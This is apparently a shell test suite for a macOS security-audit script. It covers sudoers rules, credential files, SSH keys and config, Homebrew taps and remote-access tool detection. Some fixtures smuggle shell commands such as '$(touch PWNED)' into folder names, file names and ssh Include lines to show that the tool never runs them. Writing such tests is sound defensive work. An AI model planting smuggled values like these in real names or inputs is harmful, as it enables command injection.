check "G7 alias holding a shell" has "$T/g7.out" $'MA-ACCOUNTS-009\tHIGH\tc ALL'
check "G7 ssh-keygen is not ssh" has "$T/g7.out" $'MA-ACCOUNTS-006\tLOW\td ALL'
check "G7 one line per rule" [ "$(grep -c . "$T/g7.out")" -eq 13 ]
check "G7 command with its own Runas spec and NOPASSWD" has "$T/g7.out" $'MA-ACCOUNTS-009\tHIGH\tx ALL'
check "G7 Runas spec after the tag carries it over" has "$T/g7.out" $'MA-ACCOUNTS-009\tHIGH\ty ALL'
check "G7 command after PASSWD is not passwordless" has "$T/g7.out" $'MA-ACCOUNTS-006\tLOW\tz ALL = (root) NOPASSWD: /bin/ls, PASSWD: /bin/sh\t/bin/ls'
check "G7 Runas list with a comma" has "$T/g7.out" $'MA-ACCOUNTS-009\tHIGH\tw ALL'
check "G7 digest spec before a shell" has "$T/g7.out" $'MA-ACCOUNTS-009\tHIGH\tu1 ALL'
check "G7 option spec before a shell" has "$T/g7.out" $'MA-ACCOUNTS-009\tHIGH\tu2 ALL'
check "G7 digest and option specs before a program list it" has "$T/g7.out" $'MA-ACCOUNTS-006\tLOW\tu3 ALL = (root) NOPASSWD: SHA512:0a1b2c3d4e5f TIMEOUT=5 /usr/bin/ssh-keygen\t/usr/bin/ssh-keygen'
check "G7 full rule text kept" has "$T/g7.out" "b ALL = (root) NOPASSWD: /usr/bin/python3"
# G14: hidden accounts.
printf '%s\n' 'hadmin 502 yes' 'huser 503 no' '_sys 200 no' | hidden_findings > "$T/g14"
check "G14 hidden admin is MEDIUM" has "$T/g14" $'MA-ACCOUNTS-013\tMEDIUM\thadmin'
check "G14 hidden user is LOW" has "$T/g14" $'MA-ACCOUNTS-014\tLOW\thuser'
check "G14 system account ignored" hasnt "$T/g14" "_sys"
# G20: home folders.
( group_has_others() { [ "$1" = 20 ]; }
  [ -n "$(home_write_risk drwxrwxr-x 20 alice)" ] && [ -z "$(home_write_risk drwxrwxr-x 99 alice)" ] &&
  [ -n "$(home_write_risk drwxr-xrwx 99 alice)" ] && [ -z "$(home_write_risk drwxr-xr-x 20 alice)" ] )
check "G20 home folder writable by staff or everyone, not by a group without other members" [ $? -eq 0 ]
# G22: sudo file owner and mode.
check "G22 stock sudoers" [ -z "$(sudo_owner_risk /etc/sudoers 'root:wheel -r--r-----')" ]
check "G22 other owner" [ -n "$(sudo_owner_risk /etc/sudoers 'bob:wheel -r--r-----')" ]
check "G22 group-writable folder" [ -n "$(sudo_owner_risk /etc/sudoers.d 'root:wheel drwxrwxr-x')" ]
check "G22 sudo without setuid" [ -n "$(sudo_owner_risk /usr/bin/sudo 'root:wheel -r-x--x--x')" ]
check "G22 stock sudo" [ -z "$(sudo_owner_risk /usr/bin/sudo 'root:wheel -r-s--x--x')" ]

# G3: credential files. Presence, mode and inline-secret state only.
cred_home() { mkdir -p "$1/.aws" "$1/.docker" "$1/.kube" "$1/.config/gh"; }
H1="$T/h1"; cred_home "$H1"
printf 'machine x login u password SECRET_A\n' > "$H1/.netrc"
printf '[prof_SECRET]\naws_access_key_id = AKIDEXAMPLE\naws_secret_access_key = SECRET_B\n' > "$H1/.aws/credentials"
printf 'https://u:SECRET_C@github.com\n' > "$H1/.git-credentials"
printf '//registry.npmjs.org/:_authToken=SECRET_D\n' > "$H1/.npmrc"
printf '[pypi]\nusername = u\npassword = SECRET_E\n' > "$H1/.pypirc"
printf '{"auths":{"r":{"auth":"SECRET_F"}}}\n' > "$H1/.docker/config.json"
printf 'users:\n- name: x\n  user:\n    token: SECRET_G\n' > "$H1/.kube/config.real"; ln -s config.real "$H1/.kube/config"
printf 'github.com:\n    oauth_token: SECRET_H\n' > "$H1/.config/gh/hosts.yml"
chmod 644 "$H1/.netrc"
H2="$T/h2"; cred_home "$H2"
printf 'machine x login u\n' > "$H2/.netrc"
printf '[default]\naws_access_key_id = AKIDEXAMPLE\n' > "$H2/.aws/credentials"
: > "$H2/.git-credentials"
printf '//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n' > "$H2/.npmrc"
printf '[pypi]\nusername = u\n' > "$H2/.pypirc"
printf '{"credsStore":"osxkeychain"}\n' > "$H2/.docker/config.json"
printf 'users:\n- name: x\n  user:\n    exec: {}\n' > "$H2/.kube/config"
printf 'github.com:\n    user: u\n' > "$H2/.config/gh/hosts.yml"
cred_scan "$H1" > "$T/g3a"; cred_scan "$H2" > "$T/g3b"
check "G3 no secret value or profile name" [ -z "$(cat "$T/g3a" "$T/g3b" | grep -E 'SECRET|AKID|prof_')" ]
check "G3 eight files with an inline secret" [ "$(awk -F'\t' '$3 == "yes"' "$T/g3a" | grep -c .)" -eq 8 ]
check "G3 eight files without one" [ "$(awk -F'\t' '$3 == "no"' "$T/g3b" | grep -c .)" -eq 8 ]
check "G3 mode shown" has "$T/g3a" $'.netrc\t-rw-r--r--'
check "G3 symlinked file reports the target mode" [ "$(awk -F'\t' '$1 == ".kube/config" {print substr($2, 1, 10)}' "$T/g3a")" = "-rw-------" ]
# G4: SSH private keys from headers only.
K="$T/keys"; mkdir "$K"
ssh-keygen -q -t ed25519 -N '' -C SECRET_C1 -f "$K/plain"
ssh-keygen -q -t ed25519 -N 'test-passphrase' -f "$K/locked"
ssh-keygen -q -t rsa -b 2048 -m PEM -N '' -f "$K/pem_plain"
ssh-keygen -q -t rsa -b 2048 -m PEM -N 'test-passphrase' -f "$K/pem_locked"
ssh-keygen -q -t rsa -b 2048 -m PKCS8 -N 'test-passphrase' -f "$K/p8"
{ head -1 "$K/plain"; sed '1d;$d' "$K/plain" | tr -d '\n'; echo; tail -1 "$K/plain"; } > "$K/oneline"
cp "$K/plain" "$K/x.pub"; echo "not a key" > "$K/notes"
check "G4 OpenSSH none" [ "$(ssh_key_state "$K/plain")" = "no passphrase" ]
check "G4 OpenSSH with a passphrase" [ "$(ssh_key_state "$K/locked")" = passphrase ]
check "G4 PEM without ENCRYPTED" [ "$(ssh_key_state "$K/pem_plain")" = "no passphrase" ]
check "G4 PEM with ENCRYPTED" [ "$(ssh_key_state "$K/pem_locked")" = passphrase ]
check "G4 PKCS#8 encrypted" [ "$(ssh_key_state "$K/p8")" = passphrase ]
check "G4 one-line OpenSSH key" [ "$(ssh_key_state "$K/oneline")" = "no passphrase" ]
check "G4 not a key" [ -z "$(ssh_key_state "$K/notes")" ]
check "G4 private key named .pub is a private key" [ "$(ssh_key_state "$K/x.pub")" = "no passphrase" ]
printf -- '-----BEGIN OPENSSH PRIVATE KEY-----\r\nDUMMYBODYTEXT\r\n-----END OPENSSH PRIVATE KEY-----\r\n' > "$K/crlf.pub"
check "G4 CRLF private key named .pub is a private key" [ -n "$(ssh_key_state "$K/crlf.pub")" ]
check "G4 private-key function never runs ssh-keygen" [ -z "$(type ssh_key_state | grep ssh-keygen)" ]
check "G4 public summary has no comment" [ -z "$(ssh_pub_summary "$K/plain.pub" | grep SECRET)" ]
check "G4 public summary bits and type" [ "$(ssh_pub_summary "$K/plain.pub" | cut -f2,3)" = $'256\t(ED25519)' ]
# G5, G18: SSH client options, Include handling, and loops.
S="$T/ssh"; mkdir -p "$S/home/.ssh" "$S/inc"
cat > "$S/home/.ssh/config" <<EOF
ForwardAgent yes
Include $S/inc/*.conf
Include \$(touch $T/pwned)
Include ~/.ssh/config
Host secret-host.example
  StrictHostKeyChecking=no
Host *
  StrictHostKeyChecking off
EOF
printf 'Host other.example\n  ForwardAgent yes\n' > "$S/inc/a.conf"
( THOME="$S/home"; SSH_SEEN=""; ssh_cfg "$S/home/.ssh/config" 1 all ) > "$T/g5"
check "G5 option before the first Host applies to every host" has "$T/g5" "all ForwardAgent"
check "G5 Include outside ~/.ssh under a named host" has "$T/g5" "host ForwardAgent"
check "G5 Key=value under a named host" has "$T/g5" "host StrictHostKeyChecking"
check "G5 off under Host *" has "$T/g5" "all StrictHostKeyChecking"
check "G5 host names not in the output" hasnt "$T/g5" "example"
check "G18 self-include read once" [ "$(grep -c 'all ForwardAgent' "$T/g5")" -eq 1 ]
check "G18 Include text is never run" [ ! -e "$T/pwned" ]

# G6: git hooksPath; other sections, such as a [url] with a token, never print.
printf '[core]\n\thooksPath = ~/.githooks\n[url "https://SECRET_T@github.com/"]\n\tinsteadOf = https://github.com/\n' > "$T/gitconfig"
check "G6 hooksPath found" [ "$(git_hooks_path "$T/gitconfig")" = "~/.githooks" ]
check "G6 url token not printed" [ -z "$(git_hooks_path "$T/gitconfig" | grep SECRET)" ]

# P1 to P8: the 1.3.1 fixes.
printf '%s\n' '%admin ALL=NOPASSWD: /usr/sbin/httpd' '%admin ALL=NOPASSWD: /bin/kill' '%admin ALL=NOPASSWD: /usr/sbin/apachectl' | classify_sudoers > "$T/p1"
check "P1 httpd can run other code" has "$T/p1" $'MA-ACCOUNTS-009\tHIGH\t%admin ALL=NOPASSWD: /usr/sbin/httpd'
check "P1 apachectl can run other code" has "$T/p1" $'MA-ACCOUNTS-009\tHIGH\t%admin ALL=NOPASSWD: /usr/sbin/apachectl'
check "P1 kill stays LOW" has "$T/p1" $'MA-ACCOUNTS-006\tLOW\t%admin ALL=NOPASSWD: /bin/kill'
check "P1 dtrace can run other code" [ "$(printf '%s\n' 'x ALL=NOPASSWD: /usr/sbin/dtrace' | classify_sudoers | cut -f2)" = HIGH ]

cat > "$T/p2" <<'EOF'
  0 => {
    "date" => 2026-11-24 05:00:00 +0000
    "displayName" => ""
    "displayVersion" => "10.16.0"
    "packageIdentifiers" => [
      0 => "com.example.vpn"
      1 => "com.example.vpn.helper"
    ]
    "processName" => "installer"
  }
EOF
recent_installs 2026-10-25 < "$T/p2" > "$T/p2.out"
check "P2 empty display name falls back to the package ID" has "$T/p2.out" "2026-11-24  com.example.vpn 10.16.0"

printf '    XProtectPlistConfigData:\n\n      Version: 5370\n\n    XProtectPlistConfigData:\n\n      Version: 5377\n      Source: Apple\n\n    XProtectPayloads:\n\n      Version: 171\n' | xprotect_versions > "$T/p3"
check "P3 latest version of each XProtect component" [ "$(paste -sd, - < "$T/p3")" = "XProtectPayloads 171,XProtectPlistConfigData 5377" ]

printf '  101 /Applications/Codex.app/Contents/Helpers/Codex (Aperitif).app/Contents/MacOS/Codex (Aperitif)\n  202 /usr/libexec/trustd\n' > "$T/psmap"
cat > "$T/p5" <<'EOF'
tcp4       0      0  192.168.1.5.50000      172.64.148.235.443     ESTABLISHED  131072  131072  10  0 Codex (Aperitif):101 00102 00000008 0000000000000001 00000000 00000800 1 0 000001 0
tcp4       0      0  192.168.1.5.50001      17.253.17.201.443      ESTABLISHED  131072  131072  10  0 trustd:202 00102 00000008 0000000000000002 00000000 00000800 1 0 000001 0
tcp4       0      0  192.168.1.5.50002      15.197.251.99.443      ESTABLISHED  131072  131072  10  0 Helper (R:303 00102 00000008 0000000000000003 00000000 00000800 1 0 000001 0
tcp4       0      0  127.0.0.1.50003        127.0.0.1.8021         ESTABLISHED  131072  131072  10  0 trustd:202 00102 00000008 0000000000000004 00000000 00000800 1 0 000001 0
EOF
outbound_conns "$T/psmap" < "$T/p5" > "$T/p5.out"
check "P5 name with spaces comes from ps" has "$T/p5.out" "Codex (Aperitif) 172.64.148.235"
check "P5 plain name" has "$T/p5.out" "trustd 17.253.17.201"
check "P5 unknown PID keeps the netstat name" has "$T/p5.out" "(R 15.197.251.99"
check "P5 local connections skipped" [ "$(grep -c . "$T/p5.out")" -eq 3 ]

check "P6 command words with spaces are quoted" [ "$(shown_cmd sh -c 'memory_pressure | tail -2' x)" = "sh -c 'memory_pressure | tail -2' x" ]
check "P6 single quote inside a word" [ "$(shown_cmd echo "it's")" = "echo 'it'\\''s'" ]
check "P6 plain words unquoted" [ "$(shown_cmd /usr/bin/tmutil listlocalsnapshots /)" = "/usr/bin/tmutil listlocalsnapshots /" ]

BODY="$T/p7"; : > "$BODY"
printf '' | block "Empty check"; printf '\n  \n' | block "Blank check"; printf 'a\n' | block "Full check"
check "P7 empty block says none" has "$T/p7" "- Empty check: none"
check "P7 blank block says none" has "$T/p7" "- Blank check: none"
check "P7 full block keeps its text" has "$T/p7" "**Full check**"
check "P7 one code block" [ "$(grep -c '^```text$' "$T/p7")" -eq 1 ]

THOME=/Users/bob
check "P8 user folder label" [ "$(nmh_label "/Users/bob/Library/Application Support/Google/Chrome/NativeMessagingHosts")" = "Google/Chrome" ]
check "P8 system Chrome folder label" [ "$(nmh_label /Library/Google/Chrome/NativeMessagingHosts)" = "Google/Chrome" ]
check "P8 system Mozilla folder label" [ "$(nmh_label "/Library/Application Support/Mozilla/NativeMessagingHosts")" = "Mozilla" ]

# Q1 and Q2: the 1.3.2 login-record fixes.
check "Q1 rules turn off set_utmp and keep use_pty" has "$T/f1" 'Defaults!MACASSAY always_set_home, !set_utmp'
check "Q1 no use_pty change" hasnt "$T/f1" "use_pty"
check "Q1 visudo accepts the rules" visudo_ok "$T/f1"

mkdir -p "$T/q2/open" "$T/q2/-x \$(touch PWNED) y"
chmod 755 "$T/q2/open"
( cd "$T/q2" && /bin/sh -c "$WRITABLE_SH" sh "$T/q2/open" /System "$T/q2/missing" "$T/q2/-x \$(touch PWNED) y" ) > "$T/q2.out"
check "Q2 writable folder printed" has "$T/q2.out" "$T/q2/open"
check "Q2 folder name with shell syntax printed unchanged" has "$T/q2.out" "$T/q2/-x \$(touch PWNED) y"
check "Q2 no command ran from a folder name" [ ! -e "$T/q2/PWNED" ]
check "Q2 read-only and missing folders skipped" [ "$(grep -c . "$T/q2.out")" -eq 2 ]
check "Q2 no arguments prints nothing" [ -z "$(/bin/sh -c "$WRITABLE_SH" sh)" ]

# Q3 to Q7: the 1.3.2 report fixes.
q3rec() { printf '  0 => {\n    "date" => 2026-11-20 05:00:00 +0000\n    "displayName" => "%s"\n' "$1"
  [ -n "$3" ] && printf '    "packageIdentifiers" => [\n      0 => "%s"\n    ]\n' "$3"
  printf '    "processName" => "%s"\n  }\n' "$2"; }
{ q3rec "Numbers" appstoreagent com.apple.pkg.Numbers16; q3rec "Xcode" appstored com.apple.pkg.Xcode
  q3rec "XProtectCloudKitUpdate" XProtectUpdateService ""; q3rec "macOS Update" softwareupdated com.apple.pkg.update
  q3rec "Command Line Tools" softwareupdate com.apple.pkg.CLTools_Executables; q3rec "macOS" bootinstalld com.apple.pkg.InstallAssistant
  q3rec "Store App" appstoreagent com.example.storeapp; q3rec "Fake Apple" installer com.apple.pkg.Fake
  q3rec "" Installer com.example.noname; q3rec "RosettaUpdateAuto" CoreServicesUIAgent com.apple.pkg.RosettaUpdateAuto; } | recent_installs 2026-10-25 > "$T/q3"
check "Q3 Apple installs dropped" [ -z "$(grep -E 'Numbers|Xcode|XProtect|macOS|Command Line|Rosetta' "$T/q3")" ]
check "Q3 third-party App Store app kept" has "$T/q3" "2026-11-20  Store App"
check "Q3 hand-installed com.apple. package kept" has "$T/q3" "2026-11-20  Fake Apple"
check "Q3 empty display name shows the package ID" has "$T/q3" "2026-11-20  com.example.noname"
check "Q3 three installs listed" [ "$(grep -c . "$T/q3")" -eq 3 ]

printf '%s\n' ' 369664   0.0  90145 averylongname1 /Applications/Google Chrome.app/Contents/MacOS/Google Chrome' '  12704   4.3    378 root     /usr/libexec/opendirectoryd' | top_mem > "$T/q4"
check "Q4 path with spaces in full" has "$T/q4" "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
check "Q4 plain path and columns" has "$T/q4" "     12 MB   4.3%    378 root       /usr/libexec/opendirectoryd"
check "Q4 MB column" has "$T/q4" "    361 MB   0.0%  90145 averylongname1 /Applications/Google"

printf '%s\n' /Library/Logs/DiagnosticReports/WindowServer_2026-11-24-094451_host.cpu_resource.diag \
  /Library/Logs/DiagnosticReports/WindowServer_2026-11-21-193818_host.cpu_resource.diag \
  /Library/Logs/DiagnosticReports/avconferenced-2026-11-20-101010.ips /Library/Logs/DiagnosticReports/JetsamEvent-2026-11-20-101010.ips \
  /Library/Logs/DiagnosticReports/ServiceExtension | crash_kinds > "$T/q5"
check "Q5 .diag reports grouped" has "$T/q5" "   2 WindowServer"
check "Q5 .ips reports grouped" has "$T/q5" "   1 avconferenced"
check "Q5 name without a date kept" has "$T/q5" "   1 ServiceExtension"
check "Q5 four kinds" [ "$(grep -c . "$T/q5")" -eq 4 ]

BODY="$T/q6"; : > "$BODY"; RULES="$T/q6.rules"; : > "$RULES"; SKIPS="$T/q6.skips"; : > "$SKIPS"
q6priv() { ( TMP="$T"; priv() { printf '%b' "$Q6OUT"; }; privblk "$1" label x ); }
Q6OUT='ssh-keygen: /Users/bob/.ssh/authorized_keys: No such file or directory\r\n' q6priv "Keys (bob)"
Q6OUT='ls: /Users/bob/Library/LaunchAgents: No such file or directory\n' q6priv "Agents (bob)"
Q6OUT='total 8\n-rw-r--r--  1 501  20  10 Nov 20 10:00 ok.plist\n-rw-r--r--  1 501  20  10 Nov 20 10:00 evil.plist: No such file or directory\n' q6priv "Agents (carol)"
Q6OUT='/Users/dave/.ssh/authorized_keys is not a public key file.\n' q6priv "Keys (dave)"
check "Q6 missing file ending in CR LF says none" has "$T/q6" "- Keys (bob): none"
check "Q6 missing folder says none" has "$T/q6" "- Agents (bob): none"
check "Q6 a file name cannot hide its own line" has "$T/q6" "evil.plist: No such file or directory"
check "Q6 other errors kept" has "$T/q6" "is not a public key file."

BODY="$T/q7"; : > "$BODY"
say "- a: b"; printf 'x\n' | block "Block title"; say "- c: d"; run "Run title" echo y
blank_before() { [ "$(awk -v t="**$1**" '$0 == t {print "[" prev "]"} {prev = $0}' "$T/q7")" = "[]" ]; }
check "Q7 blank line before a block title" blank_before "Block title"
check "Q7 blank line before a run title" blank_before "Run title"

# R1: installed remote-access tools from folder names. Names are matched as text, never run.
R1R="$T/r1root"; R1H="$T/r1home"
mkdir -p "$R1R/Applications/TeamViewer.app" "$R1R/Applications/RealVNC Viewer.app" "$R1R/Applications/Screens 5.app" \
  "$R1R/Applications/Jump Desktop.app" "$R1R/Applications/DaVinci Resolve.app" "$R1R/Applications/Zoho Mail.app" \
  "$R1R/Applications/.com.bomgar.scc.ab12cd34" "$R1R/Library/LaunchDaemons" "$R1R/Library/PrivilegedHelperTools/ChromeRemoteDesktopHost.bundle" \
  "$R1H/Library/LaunchAgents" "$R1R/Library/Application Support" "$R1R/opt"
: > "$R1R/Library/LaunchDaemons/com.teamviewer.teamviewer_service.plist"
: > "$R1H/Library/LaunchAgents/screenconnect-1a2b3c-onlogin.plist"
: > "$R1H/Library/LaunchAgents/-x \$(touch PWNED) logmein.plist"
: > "$R1R/Library/LaunchDaemons/AppleVNCServer.plist"
remote_places "$R1R" "$R1H" | remote_installed > "$T/ri1" 2> "$T/ri1.err"
check "R1 Chrome Remote Desktop helper alone" has "$T/ri1" $'Chrome Remote Desktop\thelper'
check "R1 TeamViewer once with app and daemon" [ "$(grep -c '^TeamViewer' "$T/ri1")" = 1 ]
check "R1 TeamViewer places" has "$T/ri1" $'TeamViewer\tapp, launch daemon'
check "R1 hidden BeyondTrust folder" has "$T/ri1" $'BeyondTrust (Bomgar)\tapp'
check "R1 ScreenConnect launch agent" has "$T/ri1" $'ConnectWise ScreenConnect\tlaunch agent'
check "R1 odd name matched as text" has "$T/ri1" $'LogMeIn\tlaunch agent'
check "R1 no PWNED file" not [ -e PWNED ]
check "R1 no PWNED file in the test folder" not [ -e "$T/PWNED" ]
for v in "RealVNC" "Screens" "Jump Desktop" "Resolve" "Zoho" "Apple"; do check "R1 $v viewer or other app gives nothing" hasnt "$T/ri1" "$v"; done
check "R1 five tools only" [ "$(grep -c . "$T/ri1")" = 5 ]
check "R1 items name each match with its place" has "$T/ri1" "app TeamViewer.app, launch daemon com.teamviewer.teamviewer_service.plist"

# R2: every tool with a process fragment is found running; Apple's services are not.
check "R2 Chrome Remote Desktop" [ "$(rs '/Library/PrivilegedHelperTools/ChromeRemoteDesktopHost.bundle/Contents/MacOS/remoting_me2me_host_service')" = "Chrome Remote Desktop" ]
check "R2 Parsec exact name" [ "$(rs /Applications/Parsec.app/Contents/MacOS/Parsec)" = Parsec ]
check "R2 Apple parsecd gives nothing" [ -z "$(rs /System/Library/PrivateFrameworks/CoreParsec.framework/parsecd)" ]
check "R2 JumpConnect" [ "$(rs '/Applications/Jump Desktop Connect.app/Contents/MacOS/JumpConnect')" = "Jump Desktop Connect" ]
check "R2 NoMachine nxserver.bin" [ "$(rs /Applications/NoMachine.app/Contents/Frameworks/bin/nxserver.bin)" = NoMachine ]
check "R2 TigerVNC still listed" [ "$(rs /usr/local/bin/tigervnc-server)" = TigerVNC ]
check "R2 two tools, sorted" [ "$(printf '%s\n' /a/AnyDesk /b/TeamViewer_Service /c/AnyDesk | remote_support_names | paste -sd, -)" = "AnyDesk,TeamViewer" ]

# R3: a tool installed but not running gives MA-SHARING-026, by how it can start.
R3IN=$'TeamViewer\tapp, launch daemon\tapp TeamViewer.app, launch daemon com.teamviewer.x.plist\nAnyDesk\tapp\tapp AnyDesk.app\nRustDesk\thelper\thelper com.carriez.h\nParsec\tapp\tapp Parsec.app\nZoho Assist\tapp\tapp ZohoAssist launch agent helper.app'
check "R3 launch daemon is MEDIUM" [ "$(printf '%s\n' "$R3IN" | remote_installed_findings "" | grep -c $'^MA-SHARING-026\tMEDIUM\tTeamViewer\t')" = 1 ]
check "R3 app alone is LOW" [ "$(printf '%s\n' "$R3IN" | remote_installed_findings "" | grep -c $'^MA-SHARING-026\tLOW\tAnyDesk\t')" = 1 ]
check "R3 helper is MEDIUM" [ "$(printf '%s\n' "$R3IN" | remote_installed_findings "" | grep -c $'^MA-SHARING-026\tMEDIUM\tRustDesk\t')" = 1 ]
check "R3 running tools give nothing" [ "$(printf '%s\n' "$R3IN" | remote_installed_findings "TeamViewer,Parsec" | cut -f3 | paste -sd, -)" = "AnyDesk,RustDesk,Zoho Assist" ]
check "R3 a name on disk cannot raise the severity" [ "$(printf '%s\n' "$R3IN" | remote_installed_findings "" | grep -c $'^MA-SHARING-026\tLOW\tZoho Assist\t')" = 1 ]
check "R3 the finding names the items" [ "$(printf '%s\n' "$R3IN" | remote_installed_findings "" | grep -c $'\tTeamViewer\tapp TeamViewer.app, launch daemon com.teamviewer.x.plist$')" = 1 ]

# R4: Find My off gives LOW with a battery, INFO without; on or unknown gives nothing.
check "R4 off with battery is LOW" [ "$(findmy_finding 0 1)" = $'MA-PLATFORM-019\tLOW' ]
check "R4 off without battery is INFO" [ "$(findmy_finding 0 0)" = $'MA-PLATFORM-019\tINFO' ]
check "R4 on gives nothing" [ -z "$(findmy_finding 1 1)" ]
check "R4 unknown gives nothing" [ -z "$(findmy_finding '' 1)" ]

# R5: casks that only --greedy reports.
check "R5 greedy only" [ "$(greedy_only $'a\nb' $'a\nb\nc\nd' | paste -sd, -)" = "c,d" ]
check "R5 empty plain list" [ "$(greedy_only '' $'c' | paste -sd, -)" = "c" ]
check "R5 no difference" [ -z "$(greedy_only $'a' $'a')" ]

# R6 and R8: Homebrew taps and cask apps from a fake prefix with receipts; no brew command runs.
BP="$T/brew"; mkdir -p "$BP/Library/Taps/acme/homebrew-tools" "$BP/Library/Taps/idle/homebrew-tap" "$BP/Library/Taps/homebrew/homebrew-core" \
  "$BP/Cellar/jq/1.7" "$BP/Cellar/widget/2.0" "$BP/Cellar/widget/1.0" "$BP/Cellar/broken/1" \
  "$BP/Caskroom/goodapp/.metadata" "$BP/Caskroom/rawapp/.metadata" "$BP/Caskroom/evil/.metadata" "$BP/Caskroom/cli/.metadata" "$T/apps"
printf '{"source":{"tap":"homebrew/core"}}' > "$BP/Cellar/jq/1.7/INSTALL_RECEIPT.json"
printf '{"source":{"tap":"acme/tools"}}' > "$BP/Cellar/widget/2.0/INSTALL_RECEIPT.json"
printf '{"source":{"tap":"acme/tools"}}' > "$BP/Cellar/widget/1.0/INSTALL_RECEIPT.json"
printf '{"source":' > "$BP/Cellar/broken/1/INSTALL_RECEIPT.json"
printf '{"source":{"tap":"homebrew/cask"},"uninstall_artifacts":[{"app":["Good.app"]},{"zap":[]}]}' > "$BP/Caskroom/goodapp/.metadata/INSTALL_RECEIPT.json"
printf '{"source":{"tap":"acme/tools"},"uninstall_artifacts":[{"app":["Raw.app",{"target":"Raw Renamed.app"}]}]}' > "$BP/Caskroom/rawapp/.metadata/INSTALL_RECEIPT.json"
printf '{"source":{"tap":"homebrew/cask"},"uninstall_artifacts":[{"app":["../escape.app"]},{"app":["a/b.app"]},{"app":[".hidden.app"]},{"app":["x\\tq.app"]}]}' > "$BP/Caskroom/evil/.metadata/INSTALL_RECEIPT.json"
printf '{"uninstall_artifacts":[{"binary":["cli"]}]}' > "$BP/Caskroom/cli/.metadata/INSTALL_RECEIPT.json"
# The unsafe names exist without quarantine, so only the name filter keeps them out of R8.
mkdir -p "$T/apps/Good.app" "$T/apps/Raw Renamed.app" "$T/apps/.hidden.app" "$T/apps/a/b.app" "$T/escape.app"; xattr -w com.apple.quarantine '0081;00000000;Test;' "$T/apps/Good.app"
brew_receipts "$BP" > "$T/r6rec"; brew_taps "$BP" > "$T/r6taps"
mkdir -p "$T/intel/Homebrew/bin" "$T/intel/bin" "$BP/bin"; : > "$T/intel/Homebrew/bin/brew"; ln -s ../Homebrew/bin/brew "$T/intel/bin/brew"; : > "$BP/bin/brew"
check "R6 repository behind a bin/brew link (Intel layout)" [ "$(brew_repo "$T/intel/bin/brew")" = "$(cd "$T/intel/Homebrew" && pwd -P)" ]
check "R6 repository is the prefix when bin/brew is a file" [ "$(brew_repo "$BP/bin/brew")" = "$(cd "$BP" && pwd -P)" ]
ln -s loop "$T/intel/bin/loop"
check "R6 a symlink loop ends" [ -n "$(brew_repo "$T/intel/bin/loop")" ]
check "R6 receipts skip a broken file" hasnt "$T/r6rec" "broken"
check "R6 cask app target used" has "$T/r6rec" $'cask\trawapp\tacme/tools\tRaw Renamed.app'
check "R6 cask with no tap and no app" has "$T/r6rec" $'cask\tcli\t-\t-'
check "R6 tab in a name cannot add a field" [ "$(awk -F'\t' 'NF != 4' "$T/r6rec" | wc -l | tr -d ' ')" = 0 ]
check "R6 taps exclude homebrew" [ "$(paste -sd, "$T/r6taps")" = "acme/tools,idle/tap" ]
tap_packages "$(cat "$T/r6taps")" < "$T/r6rec" > "$T/r6tp"
check "R6 tap packages, each once" has "$T/r6tp" $'acme/tools\trawapp, widget'
check "R6 idle tap listed empty" grep -qx $'idle/tap\t' "$T/r6tp"
check "R6 core packages not listed" hasnt "$T/r6tp" "jq"
tap_findings < "$T/r6tp" > "$T/r6f"
check "R6 idle tap gives MA-UPDATES-009" grep -q $'^MA-UPDATES-009\tLOW\t.*idle/tap' "$T/r6f"
check "R6 tap packages give one MA-UPDATES-010" [ "$(grep -c $'^MA-UPDATES-010\tINFO\t2 installed' "$T/r6f")" = 1 ]
cask_unquarantined "$T/apps" < "$T/r6rec" > "$T/r8"
check "R8 app without quarantine listed" has "$T/r8" "$T/apps/Raw Renamed.app (rawapp)"
check "R8 quarantined app not listed" hasnt "$T/r8" "Good.app"
check "R8 unsafe names skipped" [ "$(grep -c . "$T/r8")" = 1 ]

# R7: Homebrew settings by name and source only; no line text or value reaches the output.
printf '%s\n' '# HOMEBREW_NO_INSECURE_REDIRECT=1' 'https_proxy=http://user:secret@proxy:8080' '  HOMEBREW_VERIFY_ATTESTATIONS=1' > "$T/r7a"
printf '%s\n' 'HOMEBREW_NO_VERIFY_ATTESTATIONS=' 'HOMEBREW_GITHUB_API_TOKEN=secret' > "$T/r7b"
# shellcheck disable=SC2016  # $1 and $2 expand in the inner shell, which gets the paths as arguments
env -u HOMEBREW_NO_INSECURE_REDIRECT -u HOMEBREW_VERIFY_ATTESTATIONS HOMEBREW_NO_VERIFY_ATTESTATIONS=1 bash -c 'MACASSAY_LIB=1 . ./macassay; brew_settings "$1" "$2" /nonexistent/brew.env' sh "$T/r7a" "$T/r7b" > "$T/r7"
check "R7 set in a file" has "$T/r7" "- HOMEBREW_VERIFY_ATTESTATIONS: set ($T/r7a)"
check "R7 set in the environment, empty in a file" has "$T/r7" "- HOMEBREW_NO_VERIFY_ATTESTATIONS: set (environment)"
check "R7 commented out is not set" has "$T/r7" "- HOMEBREW_NO_INSECURE_REDIRECT: not set"
check "R7 no secret" hasnt "$T/r7" "secret"
check "R7 three lines" [ "$(grep -c . "$T/r7")" = 3 ]

# R9: section status line on stderr, counts only.
FIND="$T/r9f"; SKIPS="$T/r9s"; BODY="$T/r9b"; : > "$FIND"; : > "$SKIPS"; : > "$BODY"
# shellcheck disable=SC2034  # sect_end, sourced from macassay, reads SECT_T
SECT_T=""
{ h2 "3. Updates and installs"
  finding MA-X-001 MEDIUM X "secret text one"; finding MA-X-002 LOW X "secret text two"; skip "a check" "a reason"
  h2 "4. Platform security"; sect_end; } 2> "$T/r9"
check "R9 status line" grep -qE '^\[3/14\] Updates and installs: 2 findings \(1 MEDIUM, 1 LOW\), 1 check skipped, [0-9]+ s$' "$T/r9"
check "R9 empty section" grep -qE '^\[4/14\] Platform security: 0 findings, 0 checks skipped, [0-9]+ s$' "$T/r9"
check "R9 no finding text" hasnt "$T/r9" "secret text"
total_status 2> "$T/r9t"
check "R9 total line" grep -qE '^Total: 2 findings \(1 MEDIUM, 1 LOW\), 1 check skipped, [0-9]+ s$' "$T/r9t"
check "R9 minutes" [ "$(dur 184)" = "3 min 4 s" ]

# R10: severity counts in the header, and the section count.
printf 'HIGH\tA\tX\tt\nHIGH\tB\tX\tt\nMEDIUM\tC\tX\tt\nLOW\tD\tX\tt\nLOW\tE\tX\tt\nLOW\tF\tX\tt\n' > "$T/r10"
check "R10 header counts" [ "$(sev_header "$T/r10")" = "- Findings: **2 HIGH**, **1 MEDIUM**, 3 LOW, 0 INFO" ]
: > "$T/r10e"
check "R10 no findings" [ "$(sev_header "$T/r10e")" = "- Findings: none" ]
